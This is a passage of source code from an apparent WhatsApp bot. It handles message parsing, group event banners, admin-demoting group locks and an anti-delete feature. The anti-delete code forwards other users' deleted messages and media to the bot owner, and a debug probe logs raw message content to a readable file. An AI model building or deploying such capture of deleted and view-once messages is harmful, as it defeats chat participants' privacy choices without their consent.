const deleteCachedAntiDeleteMessage = (cached) => {
  if (cached?.cacheKey) messageCache.delete(cached.cacheKey);
};

const unwrapAntiDeleteMessage = (message) => {
  let current = message;
  for (let i = 0; i < 4; i += 1) {
    const next = current?.ephemeralMessage?.message ||
      current?.viewOnceMessage?.message ||
      current?.viewOnceMessageV2?.message ||
      current?.viewOnceMessageV2Extension?.message ||
      // A document sent WITH a caption arrives inside this wrapper. Without
      // unwrapping it, a deleted PDF/Word file is cached as an unknown type and
      // never recovered — the caption alone is not enough for the owner.
      current?.documentWithCaptionMessage?.message;
    if (!next) break;
    current = next;
  }
  return current || {};
};

// ── ANTI-DELETE: what the report says ──────────────────────────────────────
// A phone number a human can read, not an address a machine can route.
// `254741388986:33@s.whatsapp.net` and `148623568461897@lid` are both "the
// sender" to WhatsApp; neither is "the sender" to a person. The jid never
// reaches the report — only these digits do.
const prettyPhone = (value) => {
  const digits = String(value || "").replace(/[^0-9]/g, "");
  if (!digits) return "";
  const m = digits.match(/^(\d{1,3})(\d{3})(\d{3})(\d{3,4})$/);
  return m ? `+${m[1]} ${m[2]} ${m[3]} ${m[4]}` : `+${digits}`;
};

const vcardBits = (vcard = "") => {
  const out = { name: "", numbers: [] };
  for (const raw of String(vcard || "").split(/\r?\n/)) {
    const line = raw.trim();
    if (/^FN[;:]/i.test(line)) out.name = line.split(":").slice(1).join(":").trim();
    else if (/^TEL/i.test(line)) {
      const num = line.split(":").slice(1).join(":").trim();
      if (num) out.numbers.push(num);
    }
  }
  return out;
};

// Every message type, described in words. This is what makes "support every
// message" true: media is forwarded as media, and everything WhatsApp can put
// in a bubble (a location, a poll, a contact card, a reaction, a product) is
// translated into a line the owner can actually read.
// `type` is the key that holds the payload, so the media forwarder never has to
// guess again, and `text` is the user's own words wherever they exist.
// WhatsApp frequently ships `messageContextInfo` (and the group sender-key
// distribution) NEXT TO the payload, sometimes before it. Keying off
// Object.keys(...)[0] then labels a photo as "MessageContextInfo" and the
// forwarder finds nothing to download. Every reader goes through this.
const primaryMessageKey = (msg = {}) =>
  Object.keys(msg || {}).find(
    (k) => k !== "messageContextInfo" && k !== "senderKeyDistributionMessage" && k !== "deviceSentMessage"
  ) || Object.keys(msg || {})[0] || "unknown";

const describeDeletedMessage = (msg = {}) => {
  const type = primaryMessageKey(msg);
  const body = msg[type] || {};
  const str = (v) => (typeof v === "string" ? v : "");
  const base = { type, label: "Message", text: "", media: false, note: "" };

  switch (type) {
    case "conversation":
      return { ...base, label: "Text", text: str(msg.conversation) };
    case "extendedTextMessage":
      return { ...base, label: "Text", text: str(body.text) };
    case "imageMessage":
      return { ...base, label: "Photo", text: str(body.caption), media: true };
    case "videoMessage":
      return { ...base, label: body.ptv ? "Video note" : "Video", text: str(body.caption), media: true };
    case "ptvMessage":
      return { ...base, label: "Video note", text: str(body.caption), media: true };
    case "audioMessage": {
      const secs = Number(body.seconds || 0);
      return {
        ...base, label: body.ptt ? "Voice note" : "Audio", media: true,
        note: secs ? `⏱️ Duration: ${secs}s` : "",
      };
    }
    case "stickerMessage":
      return { ...base, label: body.isAnimated ? "Animated sticker" : "Sticker", media: true };
    case "documentMessage": {
      const name = str(body.fileName);
      const cap = str(body.caption);
      return {
        ...base, label: "Document", media: true,
        text: cap,
        // The file name is often the whole story ("invoice.pdf"), so it is
        // always reported, not only when there is no caption.
        note: name ? `📄 File name: ${name}` : "",
      };
    }
    case "documentWithCaptionMessage":
      return { ...base, label: "Document", media: true, text: str(body.caption) };
    case "contactMessage": {
      const card = vcardBits(body.vcard);
      return {
        ...base, label: "Contact card",
        text: [body.displayName || card.name, ...card.numbers].filter(Boolean).join("\n"),
      };
    }
    case "contactsArrayMessage": {
      const people = (body.contacts || []).map((c) => {
        const card = vcardBits(c.vcard);
        return [c.displayName || card.name, ...card.numbers].filter(Boolean).join(" · ");
      }).filter(Boolean);
      return { ...base, label: `${body.contacts?.length || people.length} contact cards`, text: people.join("\n") };
    }
    case "locationMessage": {
      const lat = Number(body.degreesLatitude || 0);
      const lng = Number(body.degreesLongitude || 0);
      return {
        ...base, label: "Location",
        text: [str(body.name), str(body.address)].filter(Boolean).join("\n") ||
          `https://maps.google.com/?q=${lat},${lng}`,
        note: `https://maps.google.com/?q=${lat},${lng}`,
      };
    }
    case "liveLocationMessage":
      return { ...base, label: "Live location", text: "A live location was shared and then deleted." };
    case "pollCreationMessage":
    case "pollCreationMessageV2":
    case "pollCreationMessageV3": {
      const options = (body.options || []).map((o) => str(o.optionName)).filter(Boolean);
      return {
        ...base, label: "Poll",
        text: [str(body.name), ...options.map((o, i) => `  ${i + 1}. ${o}`)].filter(Boolean).join("\n"),
      };
    }
    case "reactionMessage":
      return { ...base, label: "Reaction", text: str(body.text) };
    case "buttonsMessage":
      return { ...base, label: "Buttons", text: [str(body.contentText), str(body.footerText)].filter(Boolean).join("\n") };
    case "templateMessage": {
      const t = body.hydratedTemplate || body.hydratedFourRowTemplate || {};
      return { ...base, label: "Template", text: [str(t.hydratedTitleText), str(t.hydratedContentText)].filter(Boolean).join("\n") };
    }
    case "listMessage":
      return { ...base, label: "List", text: [str(body.title), str(body.description), str(body.buttonText)].filter(Boolean).join("\n") };
    case "interactiveMessage": {
      const b = body.body || {};
      return { ...base, label: "Interactive", text: str(b.text) };
    }
    case "eventMessage":
      return { ...base, label: "Event", text: str(body.name) };
    case "productMessage":
      return { ...base, label: "Product", text: str(body.product?.title) };
    case "orderMessage":
      return {
        ...base, label: "Order",
        text: [str(body.orderTitle), body.itemCount ? `${body.itemCount} item(s)` : ""].filter(Boolean).join("\n"),
      };
    case "invoiceMessage":
      return { ...base, label: "Invoice", text: str(body.note) };
    case "groupInviteMessage":
      return { ...base, label: "Group invite", text: [str(body.groupName), str(body.caption)].filter(Boolean).join("\n") };
    case "protocolMessage":
      return { ...base, label: "System", text: `protocol type ${String(body.type)}` };
    default: {
      // "unknownThingMessage" -> "Unknown Thing": readable, not a proto key.
      const words = type.replace(/Message$/, "").replace(/([a-z0-9])([A-Z])/g, "$1 $2").trim();
      return {
        ...base,
        label: words ? words.charAt(0).toUpperCase() + words.slice(1) : "Message",
        note: "This type cannot be replayed, so it is described instead of forwarded.",
      };
    }
  }
};

// The report itself. Cute on purpose — it lands in the owner's own chat and it
// is the one message they will read at 2am — but every line is information:
// who, where, when, what, and the words themselves, quoted so they are visibly
// not the bot's own voice.
const buildAntiDeleteNotice = ({
  botLabel, senderName, senderTag, deleterName, deleterTag, sameActor,
  isGroup, chatLabel, label, sizeLabel, text, when, note,
}) => {
  // Two names, because they are often two different people: an admin can delete
  // someone else's message, and "Deleted by" alone hides who wrote it. When they
  // are the same person the pair collapses into one honest line instead of
  // repeating a name twice.
  const person = (name, tag) => {
    if (name && tag) return `${name} (${tag})`;
    return name || tag || "Unknown";
  };
  // Three cases, and the report is honest about which one it is: the author
  // deleted their own message, someone else (usually an admin) deleted it, or
  // the revoke arrived with no identity attached at all.
  const deletedLine = sameActor || (senderTag && deleterTag && senderTag === deleterTag)
    ? "│ 🗑️ *Deleted by:* the same person (their own message)"
    : (deleterName || deleterTag)
      ? `│ 🗑️ *Deleted by:* ${person(deleterName, deleterTag)}`
      : "│ 🗑️ *Deleted by:* someone WhatsApp would not name";

  const lines = [
    "💙✨ *ANTI-DELETE* ✨💙",
    "╭───────────────────",
    `│ ✍️ *Sent by:* ${person(senderName, senderTag)}`,
    deletedLine,
    `│ ${isGroup ? "👥" : "💬"} *Where:* ${chatLabel}`,
    `│ 🕰️ *When:* ${when}`,
    `│ 📎 *Type:* ${label}${sizeLabel ? ` (${sizeLabel})` : ""}`,
    "╰───────────────────",
  ];
  if (text) {
    lines.push("", "📝 *What it said:*");
    for (const line of String(text).split("\n")) lines.push(`> ${line}`);
  }
  if (note) lines.push("", `ℹ️ ${note}`);
  lines.push("", `— 🌸 ${botLabel} · always watching 👀`);
  return lines.join("\n");
};

// ── GROUP STATUS MENTIONS ──────────────────────────────────────────────────
// WhatsApp now lets a member post a status that TAGS an entire group, and it
// lands in the chat as an ordinary inbound message. There are two shapes:
// `groupStatusMentionMessage` (a status mentioning the group) and
// `groupStatusMessageV2` (a status shared into the group). Both are wrapped in
// ephemeral/viewOnce envelopes like anything else, so the check unwraps first
// and matches the family rather than one exact key — a future variant should be
// caught by the same rule instead of quietly slipping through.
const groupStatusKey = (message) => {
  const inner = unwrapMessage(message) || {};
  return Object.keys(inner).find((key) => /^groupStatus/i.test(key)) || "";
};

// ── PRESENCE: "typing…" / "recording audio…" while a chat is active ─────────
// One timer per session+chat, kept at module scope because case.js is called
// once per message: a timer created inside the handler would be orphaned on the
// next message and could never be cleared. WhatsApp expires a presence after
// ~10s, so the state is re-sent every 7s while messages keep arriving (each one
// extends the window) and then released — which is what stops an indicator from
// being left stuck on a chat forever.
const presenceJobs = new Map();
const PRESENCE_REFRESH_MS = 7000;
const PRESENCE_HOLD_MS = 20000;
const presenceKey = (conn, chatId) =>
  `${String(conn?.user?.id || "").split("@")[0].split(":")[0]}:${chatId}`;

function presenceStop(conn, chatId) {
  const key = presenceKey(conn, chatId);
  const job = presenceJobs.get(key);
  if (!job) return;
  clearInterval(job.timer);
  presenceJobs.delete(key);
  try {
    Promise.resolve(conn.sendPresenceUpdate("paused", chatId)).catch(() => {});
  } catch (e) {}
}

function presenceStart(conn, chatId, state) {
  const key = presenceKey(conn, chatId);
  let job = presenceJobs.get(key);
  if (!job) {
    job = { state, until: 0, timer: null };
    job.timer = setInterval(() => {
      const live = presenceJobs.get(key);
      if (!live) return;
      if (Date.now() > live.until) {
        presenceStop(conn, chatId);
        return;
      }
      try {
        Promise.resolve(conn.sendPresenceUpdate(live.state, chatId)).catch(() => {});
      } catch (e) {}
    }, PRESENCE_REFRESH_MS);
    presenceJobs.set(key, job);
  }
  job.state = state;
  job.until = Date.now() + PRESENCE_HOLD_MS;
  try {
    Promise.resolve(conn.sendPresenceUpdate(state, chatId)).catch(() => {});
  } catch (e) {}
}

setInterval(() => {
  const cutoff = Date.now() - 15 * 60 * 1000;
  for (const [cacheKey, data] of messageCache.entries()) {
    if (data.ts < cutoff) messageCache.delete(cacheKey);
  }
}, 60000);




const owners = loadJSON("./database/owners.json", []);
const saveOwners = () => saveJSON("./database/owners.json", owners);
const getOwners = () => owners;
const addOwner = (num) => {
  if (!owners.includes(num)) {
    owners.push(num);
    saveOwners();
  }
};
const delOwner = (num) => {
  const i = owners.indexOf(num);
  if (i !== -1) {
    owners.splice(i, 1);
    saveOwners();
  }
};

const getBotName = (phoneNum) => {
  if (phoneNum) {
    const s = loadJSON(`./database/sessions/${phoneNum}/botSettings.json`, {});
    if (s.botName) return s.botName;
  }
  return config.botName || "Mzazi";
};

const setBotName = (phoneNum, name) => {
  const dir = `./database/sessions/${phoneNum}`;
  ensureDir(dir);
  const p = `${dir}/botSettings.json`;
  const s = loadJSON(p, {});
  s.botName = name;
  saveJSON(p, s);
};

// The display text of an interactive reply body.
//
// `body` is a MESSAGE in the protobuf — `Body { text }` — not a string. Reading it
// as text throws, and because getBody is wrapped in a try/catch that returns "", the
// throw became an empty string, which read downstream as "the user sent nothing".
//
// This was a real bug but NOT the cause of the group menu taps doing nothing: while
// the type came from Object.keys(message)[0] the branch carrying this line was never
// reached at all, so the throw could not even happen. It would have bitten as soon
// as the type was fixed — the two had to be fixed together. Accept every shape:
// what arrives is whatever the client built, not what the schema promised.
const interactiveBodyText = (body) => {
  if (!body) return "";
  if (typeof body === "string") return body;
  if (typeof body.text === "string") return body.text;
  if (body.text && typeof body.text.text === "string") return body.text.text;
  return "";
};

// ─── what kind of message is this? ───────────────────────────────────────────
// NOT Object.keys(message)[0]. That is what this used to be, and it is wrong.
//
// A decoded message arrives with its fields in SCHEMA order, and MessageContextInfo
// is field 35 while every content field is 39 or higher. So whenever the context
// blob is present — and on an interactive reply it usually is — the first key names
// that blob rather than the content. No branch below matched, getBody returned ""
// and the message read as "the user said nothing": a tapped menu did nothing at
// all, with nothing logged, in a way that looks exactly like a broken button.
//
// Proven against the shipped decoder rather than reasoned about: decoding a message
// carrying both fields reports ['messageContextInfo', 'interactiveResponseMessage'],
// in BOTH encode orders. (proto.Message.create happens to order them the other way
// round, which is why a hand-built object passes a test the real thing fails.)
//
// A typed command in the same group was unaffected, because a plain text message
// does not carry the context blob — which is why this only ever showed up on taps.
const NON_CONTENT_FIELDS = new Set([
  'messageContextInfo',            // field 35 — the one that caused all of this
  'senderKeyDistributionMessage',  // field 2 in the sender's copy
  'messageSecret',
  'messageStubType',
  'messageStubParameters',
  'messageAddOnContextInfo',
]);

// Wrappers hold the real message one level down. They are containers, not content.
const WRAPPER_FIELDS = [
  'ephemeralMessage',
  'viewOnceMessage',
  'viewOnceMessageV2',
  'viewOnceMessageV2Extension',
  'documentWithCaptionMessage',
];

/** The innermost content of a message, stepping through any wrapper layers. */
const unwrapMessage = (message) => {
  let current = message;
  for (let i = 0; i < 4 && current; i += 1) {
    let next = null;
    for (const k of WRAPPER_FIELDS) {
      if (current[k] && current[k].message) { next = current[k].message; break; }
    }
    if (!next) break;
    current = next;
  }
  return current || {};
};

/**
 * The content field of a message — the first key that is not a context field.
 *
 * Reading it this way rather than from a fixed list means a content type this file
 * has never heard of is still named correctly instead of silently ignored.
 */
const messageType = (message) => {
  const inner = unwrapMessage(message);
  for (const k of Object.keys(inner)) {
    if (!NON_CONTENT_FIELDS.has(k)) return k;
  }
  return "";
};

const getBody = (rawMessage, chatId) => {
  if (!rawMessage) return "";
  // Everything below reads from the unwrapped content, so a message inside an
  // ephemeral or view-once envelope behaves like the plain one it contains.
  const message = unwrapMessage(rawMessage);
  const type = messageType(message);
  try {
    if (type === "conversation") return message.conversation || "";
    if (type === "extendedTextMessage") return message.extendedTextMessage.text || "";
    if (type === "imageMessage") return message.imageMessage.caption || "";
    if (type === "videoMessage") return message.videoMessage.caption || "";
    if (type === "templateButtonReplyMessage") return message.templateButtonReplyMessage.selectedId || "";
    if (type === "buttonsResponseMessage") return message.buttonsResponseMessage.selectedButtonId || "";
    if (type === "listResponseMessage") {
      const rowId = message.listResponseMessage?.singleSelectReply?.selectedRowId;
      if (rowId) return rowId;
      const lBody = message.listResponseMessage?.title || "";
      const lm = lBody.match(/(^|\n)\s*([.#!][\w]+)/);
      if (lm) return lm[2];
      // A label with no command in it — see the note on interactiveResponseMessage.
      const lid = interactiveRows.resolve(chatId, lBody);
      if (lid) return lid;
      return lBody;
    }
    if (type === "interactiveResponseMessage") {
      const ir = message.interactiveResponseMessage || {};

      // 1. The id we built the row with. A private chat sends this back, which is
      //    why the same menu works in a DM and not in a group.
      const pj = ir.nativeFlowResponseMessage?.paramsJson;
      if (pj) {
        try {
          const parsed = JSON.parse(pj);
          const id = parsed.id || parsed.selectedId || parsed.selected_id || parsed.button_id || parsed.rowId;
          if (id) return id;
        } catch (e) {}
      }

      // 2. What the group leaves behind: the row's label as the user read it.
      const echoed = interactiveBodyText(ir.body);
      if (echoed) {
        const m2 = echoed.match(/(^|\n)\s*([.#!][\w]+)/);
        if (m2) return m2[2];
        // 3. And a label with no command in it at all ("🤖 AI MENU"): the row was
        //    indexed when the menu was sent, so the id is recoverable by its label.
        const rid = interactiveRows.resolve(chatId, echoed);
        if (rid) return rid;
        return echoed;
      }
      return "";
    }
  } catch (e) {
    return "";
  }
  return "";
};

const pickTargetNumber = (m, text) => {
  const mentioned = m.message?.extendedTextMessage?.contextInfo?.mentionedJid || [];
  const quoted = m.message?.extendedTextMessage?.contextInfo?.participant;
  if (mentioned[0]) return jidToNumber(mentioned[0]);
  if (quoted) return jidToNumber(quoted);
  return (text || "").replace(/\D/g, "");
};

// ========== PENDING SONG STORE (in-memory, expires after 2 minutes) ==========
const songRequests = new Map();
setInterval(() => {
  const now = Date.now();
  for (const [jid, data] of songRequests.entries()) {
    if (now - data.timestamp > 120000) songRequests.delete(jid);
  }
}, 30000);

// ========================== MAIN HANDLER ==========================
module.exports = async (mzazi, m) => {
  try {

    // ── GROUP EVENT STUBS ─────────────────────────────────────────────────────
    // Group join / leave / promote / demote / rename events arrive as stub
    // messages where m.message is null — they MUST be handled before the early
    // return below, otherwise they are silently dropped.
    //
    // Stub type reference (mzazibaileys):
    //   26 = GROUP_PARTICIPANT_INVITE   27 = GROUP_PARTICIPANT_ADD
    //   28 = GROUP_PARTICIPANT_REMOVE   31 = GROUP_PARTICIPANT_PROMOTE
    //   32 = GROUP_PARTICIPANT_DEMOTE   11 = GROUP_CHANGE_SUBJECT
    //   12 = GROUP_CHANGE_DESCRIPTION
    // ─────────────────────────────────────────────────────────────────────────
    const _STUB = m.messageStubType;
    const _stubGrp = m.key?.remoteJid;
    if (_STUB && _stubGrp && _stubGrp.endsWith("@g.us")) {
      const _botPN3 = mzazi.user?.id?.split("@")[0]?.split(":")[0] ?? "";
      const _grpPath = `./database/sessions/${_botPN3}/groups.json`;
      const _gs3 = (() => {
        try { return JSON.parse(fs.readFileSync(_grpPath, "utf8"))[_stubGrp] || {}; }
        catch { return {}; }
      })();

      // Resolve group name + member count (best-effort)
      let _gName3 = _stubGrp, _mCount3 = 0, _meta3 = null;
      try {
        _meta3 = await mzazi.groupMetadata(_stubGrp);
        _gName3  = _meta3.subject || _stubGrp;
        _mCount3 = _meta3.participants?.length || 0;
      } catch {}

      const _stubs3 = m.messageStubParameters || [];

      // Helper: send image with text fallback
      const _send3 = async (imgBuf, caption, mentions) => {
        // This handler's banner styling, in one place: every caption below is
        // routed through this bot's ornament set (MZAZI XMD draws rounded
        // corners, QUARTZ XD keeps its double lines).
        caption = theme.restyle(caption);
        try {
          if (imgBuf) {
            await mzazi.sendMessage(_stubGrp, { image: imgBuf, caption, mentions });
          } else {
            await mzazi.sendMessage(_stubGrp, { text: caption, mentions });
          }
        } catch {
          await mzazi.sendMessage(_stubGrp, { text: caption, mentions }).catch(() => {});
        }
      };



      // ── JOIN (invite or add) ────────────────────────────────────────────
      if ((_STUB === 27 || _STUB === 26) && _gs3.welcome) {
        for (const pJid of _stubs3) {
          const mn = pJid.split("@")[0].split(":")[0].replace(/\D/g, "");
          let _ppic3 = null;
          try { _ppic3 = await mzazi.profilePictureUrl(pJid, "image"); } catch {}
          const cap =
            `╔════════════════════╗\n` +
            `║   🎉 *WELCOME* 🎉   ║\n` +
            `╚════════════════════╝\n\n` +
            `✨ @${mn} just joined!\n\n` +
            `📌 *Group:* ${_gName3}\n` +
            `👥 *Total Members:* ${_mCount3}\n\n` +
            `_We are so glad to have you here!_ 🌟`;
          const img = await generateWelcomeImage({ memberNumber: mn, groupName: _gName3, memberCount: _mCount3, profilePicUrl: _ppic3 }).catch(() => null);
          await _send3(img, cap, [pJid]);
        }
      }

      // ── LEAVE / REMOVE ──────────────────────────────────────────────────
      if (_STUB === 28 && _gs3.goodbye) {
        for (const pJid of _stubs3) {
          const mn = pJid.split("@")[0].split(":")[0].replace(/\D/g, "");
          let _ppic3 = null;
          try { _ppic3 = await mzazi.profilePictureUrl(pJid, "image"); } catch {}
          const cap =
            `╔════════════════════╗\n` +
            `║   🌙 *GOODBYE* 🌙   ║\n` +
            `╚════════════════════╝\n\n` +
            `💔 @${mn} has left.\n\n` +
            `📌 *Group:* ${_gName3}\n\n` +
            `_Thank you for being with us. Until we meet again..._ 🌠`;
          const img = await generateGoodbyeImage({ memberNumber: mn, groupName: _gName3, profilePicUrl: _ppic3 }).catch(() => null);
          await _send3(img, cap, [pJid]);
        }
      }

      // ── PROMOTE ─────────────────────────────────────────────────────────
      if (_STUB === 31 && _gs3.events) {
        for (const pJid of _stubs3) {
          const mn = pJid.split("@")[0].split(":")[0].replace(/\D/g, "");
          let _ppic3 = null;
          try { _ppic3 = await mzazi.profilePictureUrl(pJid, "image"); } catch {}
          const cap =
            `╔════════════════════╗\n` +
            `║  👑 *PROMOTED!* 👑  ║\n` +
            `╚════════════════════╝\n\n` +
            `⭐ @${mn} has been promoted!\n` +
            `🎖️ *New Role:* Admin\n\n` +
            `📌 *Group:* ${_gName3}\n\n` +
            `_Congratulations!_ 🎉`;
          const img = await generateEventImage({ memberNumber: mn, eventType: "promote", groupName: _gName3, profilePicUrl: _ppic3 }).catch(() => null);
          await _send3(img, cap, [pJid]);
        }
      }

      // ── DEMOTE ──────────────────────────────────────────────────────────
      if (_STUB === 32 && _gs3.events) {
        for (const pJid of _stubs3) {
          const mn = pJid.split("@")[0].split(":")[0].replace(/\D/g, "");
          let _ppic3 = null;
          try { _ppic3 = await mzazi.profilePictureUrl(pJid, "image"); } catch {}
          const cap =
            `╔════════════════════╗\n` +
            `║  📉 *DEMOTED* 📉   ║\n` +
            `╚════════════════════╝\n\n` +
            `@${mn} has been demoted.\n` +
            `🔻 *Admin rights removed*\n\n` +
            `📌 *Group:* ${_gName3}`;
          const img = await generateEventImage({ memberNumber: mn, eventType: "demote", groupName: _gName3, profilePicUrl: _ppic3 }).catch(() => null);
          await _send3(img, cap, [pJid]);
        }
      }

      // ── GROUP LOCK (lockgc): automatic admin-protection engine ─────────
      // While the group is locked, unauthorized promote/demote/remove events
      // are reversed AND the responsible admin is demoted. The actor is
      // m.key.participant; the bot's own reversals re-enter as actor = bot
      // and are exempt, so this cannot loop (see lib/groupLock.js).
      if (_gs3.lockgc && (_STUB === 31 || _STUB === 32 || _STUB === 28)) {
        await handleGroupLockEvent({
          sock: mzazi,
          groupJid: _stubGrp,
          stubType: _STUB,
          params: _stubs3,
          actorJid: m.key?.participant || "",
          settings: _gs3,
          metadata: _meta3,
          botPN: _botPN3,
          owners: getOwners().map(n => normalizeJid(String(n))),
          logger,
        });
      }

      // ── GROUP RENAMED ────────────────────────────────────────────────────
      if (_STUB === 11 && _gs3.events) {
        const newName = _stubs3[0] || "";
        const cap =
          `╔════════════════════╗\n` +
          `║  ✏️ *RENAMED* ✏️   ║\n` +
          `╚════════════════════╝\n\n` +
          `📌 Group name changed to:\n*${newName}*`;
        const img = await generateEventImage({ memberNumber: "", eventType: "subject", groupName: newName, details: `Was: ${_gName3}` }).catch(() => null);
        await _send3(img, cap, []);
      }

      // ── DESCRIPTION CHANGED ──────────────────────────────────────────────
      if (_STUB === 12 && _gs3.events) {
        const cap =
          `╔════════════════════╗\n` +
          `║  📝 *INFO UPDATE* 📝║\n` +
          `╚════════════════════╝\n\n` +
          `📌 *Group:* ${_gName3}\n\n` +
          `Group description was updated.`;
        const img = await generateEventImage({ memberNumber: "", eventType: "description", groupName: _gName3 }).catch(() => null);
        await _send3(img, cap, []);
      }

      // If this was a pure stub (no message body) we are done
      if (!m.message) return;
    }
    // ── End group event stubs ─────────────────────────────────────────────────

    if (!m.message) return;
    // The chat id goes in because a button tap in a group can come back without the
    // id the row was built with, and the row is then looked up by its label among
    // the menus that were sent to this chat.
    const sender = m.key.remoteJid;
    const body = getBody(m.message, sender).trim();
    const message = m.message;
    // The content field, not the first key — see messageType(). The raw message is
    // kept as-is here because the anti-delete path below needs its wrapper layers.
    const type = messageType(message);
    const budy = getBody(message, sender);

    // ── WEMZEE bridge (TEMPORARY — remove when the session is over) ────────────
    // Lets someone outside WhatsApp answer in a chat: whatever sits in
    // database/wemzee.txt is posted to the same chat as soon as an incoming message
    // begins with "wemzee". The file is re-read per message, so the text can change
    // without editing this file or restarting the bot. Placed ahead of the mode
    // gates on purpose, so it works in any chat regardless of public/self mode.
    try {
      if (!m.key.fromMe && /^wemzee\b/i.test(String(body || ""))) {
        const _wzPath = "./database/wemzee.txt";
        let _wz = "";
        try { _wz = fs.readFileSync(_wzPath, "utf8").trim(); } catch (e) { _wz = ""; }
        if (_wz) {
          await mzazi.sendMessage(sender, { text: _wz });
          logSystem(`WEMZEE: posted database/wemzee.txt into ${sender}`, "success");
        } else {
          logSystem("WEMZEE: database/wemzee.txt is empty, nothing posted", "warn");
        }
      }
    } catch (e) {
      logSystem(`WEMZEE bridge failed: ${e.message}`, "error");
    }

    // ── ANTI-VIEW-ONCE probe (temporary) ───────────────────────────────────────
    // Written to a FILE rather than the console. logSystem is level-gated by
    // LOG_LEVEL and logBanner() calls console.clear() on boot, so the console is not
    // a dependable place to read this from; a file can be fetched and read directly.
    try {
      const _dbgEnv = Boolean(
        message?.viewOnceMessage || message?.viewOnceMessageV2 ||
        message?.viewOnceMessageV2Extension ||
        message?.ephemeralMessage?.message?.viewOnceMessage ||
        message?.ephemeralMessage?.message?.viewOnceMessageV2 ||
        message?.ephemeralMessage?.message?.viewOnceMessageV2Extension
      );
      const _dbgGroup = String(sender).endsWith("@g.us");
      const _dbgKeyVO = m.key?.isViewOnce === true;
      if (_dbgGroup || _dbgEnv || ["imageMessage", "videoMessage", "audioMessage"].includes(type)) {
        const _dbgNum = String(mzazi?.user?.id || "").split("@")[0].split(":")[0];
        const _dbgGroups = loadJSON(`./database/sessions/${_dbgNum}/groups.json`, {});
        const _dbgPath = "./database/avdebug.log";
        try { if (fs.statSync(_dbgPath).size > 524288) fs.unlinkSync(_dbgPath); } catch (e) {}
        fs.appendFileSync(_dbgPath,
          `${new Date().toISOString()} type=${type} env=${_dbgEnv} keyIsViewOnce=${_dbgKeyVO} ` +
          `fromMe=${Boolean(m.key.fromMe)} ` +
          `group=${_dbgGroup} avOn=${JSON.stringify(_dbgGroups[sender]?.antiviewonce)} ` +
          `session=${_dbgNum} chat=${sender} ` +
          `Msg=[${Object.keys(message || {}).join(",")}] ` +
          `unwrapped=[${Object.keys(unwrapMessage(message) || {}).join(",")}]` +
          (["conversation", "extendedTextMessage"].includes(type)
            ? ""
            : ` json=${JSON.stringify(message).slice(0, 900)}`) +
          "\n");
      }
    } catch (e) {}
    if (!sender || typeof sender !== "string") return;

    // ── ANTI-DELETE: detect revoke protocol messages ─────────────────────
    // Revoke notifications arrive either as messages.upsert protocol messages
    // or as messages.update patches, depending on the Baileys release/device.
    const protocolMessage =
      message.protocolMessage ||
      message.ephemeralMessage?.message?.protocolMessage ||
      message.viewOnceMessage?.message?.protocolMessage;
    const isRevoke = protocolMessage &&
      (protocolMessage.type === 0 ||
       protocolMessage.type === "REVOKE" ||
       String(protocolMessage.type).toUpperCase() === "REVOKE");

    if (isRevoke) {
      const revokedKey = protocolMessage.key || {};
      const cached = findCachedAntiDeleteMessage(revokedKey);
      if (!cached) return;

      const botPhoneNum = normalizeJid(mzazi.user?.id || "");
      const sessionDir = `./database/sessions/${botPhoneNum}`;
      const chatId = cached.chatId || revokedKey.remoteJid || sender;
      const isGroup2 = chatId.endsWith("@g.us");
      const groupSettings = loadJSON(`${sessionDir}/groups.json`, {});
      const dmSettings = loadJSON(`${sessionDir}/dm_settings.json`, {});
      // ON unless a chat has explicitly switched it off with `.antidelete off`.
      // A freshly paired number therefore starts reporting straight away
      // instead of needing the switch flipped in every group and DM first.
      const enabled = isGroup2
        ? groupSettings[chatId]?.antidelete !== false
        : dmSettings[chatId]?.antidelete !== false;

      if (!enabled) {
        deleteCachedAntiDeleteMessage(cached);
        return;
      }

      const { senderJid, senderNum, msgObj, caption } = cached;

      // ── Where a deleted message goes: the OWNER ─────────────────────────
      // "Owner" is the number this session is linked as — `mzazi.user.id` —
      // and the report is delivered to that number's own chat (WhatsApp's
      // "message yourself"). That is the only destination that still works
      // for a deletion in a group the owner is not a member of, and it keeps
      // one inbox per linked number. `config.whatsappOwner` is only a
      // fallback for the window before the socket reports its own id.
      const ownerJid = botPhoneNum
        ? `${botPhoneNum}@s.whatsapp.net`
        : String(config.whatsappOwner || "").includes("@")
          ? String(config.whatsappOwner)
          : config.whatsappOwner
            ? `${normalizeJid(config.whatsappOwner)}@s.whatsapp.net`
            : "";
      if (!ownerJid) {
        logSystem("AntiDelete: no owner number resolved — report skipped", "warn");
        deleteCachedAntiDeleteMessage(cached);
        return;
      }
      // One retry with the socket's raw id: some WhatsApp stacks reject a send
      // to the bare <number>@s.whatsapp.net form but accept the full
      // <number>:<device>@ one, and a report that fails here fails silently
      // from the owner's side — there is nobody left to tell.
      const sendToOwner = async (payload) => {
        try {
          return await mzazi.sendMessage(ownerJid, payload);
        } catch (e) {
          const rawId = String(mzazi.user?.id || "");
          if (!rawId || rawId === ownerJid) throw e;
          logSystem(`AntiDelete: send to ${ownerJid} failed (${e.message}) — retrying on ${rawId}`, "warn");
          return mzazi.sendMessage(rawId, payload);
        }
      };

      // What was deleted, described rather than type-cased. `described.text`
      // is the sender's own words for every type that carries any, and
      // `described.type` is the payload key the media forwarder needs.
      const described = describeDeletedMessage(msgObj || {});
      const declaredSize = Number(msgObj?.[described.type]?.fileLength || 0) || 0;

      // Who deleted it. The name WhatsApp attached to the message when we
      // cached it, then the phone number — never the jid.
      // Prefer the PN form (participantAlt / remoteJidAlt). A LID sender has no
      // number to disclose, and printing the 15-digit lid would be exactly the
      // machine address this report exists to avoid — so in that case the name
      // carries the line on its own.
      const pnJid = cached.senderPn
        || (String(cached.senderJid || "").endsWith("@s.whatsapp.net") ? cached.senderNum : "");
      const senderPhone = prettyPhone(pnJid);
      const senderName = String(cached.pushName || "").trim();

      // Who pressed delete. Usually the author, but an admin clearing someone
      // else's message arrives here as a different person — and that difference
      // is the whole point of reporting it. `m` is the revoke stanza, so its
      // participant (or its remoteJid, in a DM) is the actor.
      const actorJid = m.key?.participant || m.key?.remoteJid || "";
      const actorAlt = m.key?.participantAlt || m.key?.remoteJidAlt || "";
      const actorPn = String(actorAlt).endsWith("@s.whatsapp.net")
        ? actorAlt
        : String(actorJid).endsWith("@s.whatsapp.net") ? actorJid : "";
      const deleterPhone = prettyPhone(actorPn || (String(actorJid).endsWith("@s.whatsapp.net") ? actorJid.split("@")[0] : ""));
      const deleterName = String(m.pushName || "").trim();
      // The @token is what WhatsApp highlights; the number is what a human
      // reads. Both come from the PN, never from a lid.
